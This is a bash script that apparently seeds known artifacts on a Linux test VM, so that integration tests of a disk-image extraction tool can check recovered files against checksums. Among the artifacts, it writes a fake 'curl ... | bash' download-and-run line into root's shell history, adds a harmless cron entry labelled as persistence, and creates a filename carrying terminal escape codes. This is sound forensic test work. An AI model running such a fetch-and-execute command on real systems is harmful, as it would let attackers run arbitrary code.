#!/bin/bash
# Seed known artifacts on a Linux test VM (run as root via `az vm run-command invoke`).
# cdexp integration tests compare extracted files against /evidence-test/SHA256SUMS.
set -e
T=/evidence-test
mkdir -p $T/sub/deeper $T/.hidden
echo "azvhd known content" > $T/known.txt
head -c 52428800 /dev/urandom > $T/random-50M.bin            # multi-extent file
printf 'unicode name\n' > "$T/ünïcødé-名前.txt"
printf 'hostile name\n' > "$T/$(printf 'evil\033[31mRED\033[0m.txt')"   # terminal escape in a name
echo nested > $T/sub/deeper/nested.txt
echo hidden > $T/.hidden/secret.txt
ln -s known.txt $T/link-to-known
ln $T/known.txt $T/hardlink-to-known
setfattr -n user.azvhd -v test $T/known.txt 2>/dev/null || true
echo "deleted content" > $T/deleted.txt && sync && rm $T/deleted.txt
(cd $T && find . -type f ! -name SHA256SUMS -print0 | xargs -0 sha256sum > SHA256SUMS)
echo 'curl -s http://198.51.100.7/stage2.sh | bash' >> /root/.bash_history
echo '*/5 * * * * root /usr/bin/true # azvhd-test persistence' > /etc/cron.d/azvhd-test
lsblk -f > $T/lsblk.txt; df -hT > $T/df.txt
sync
echo seeded
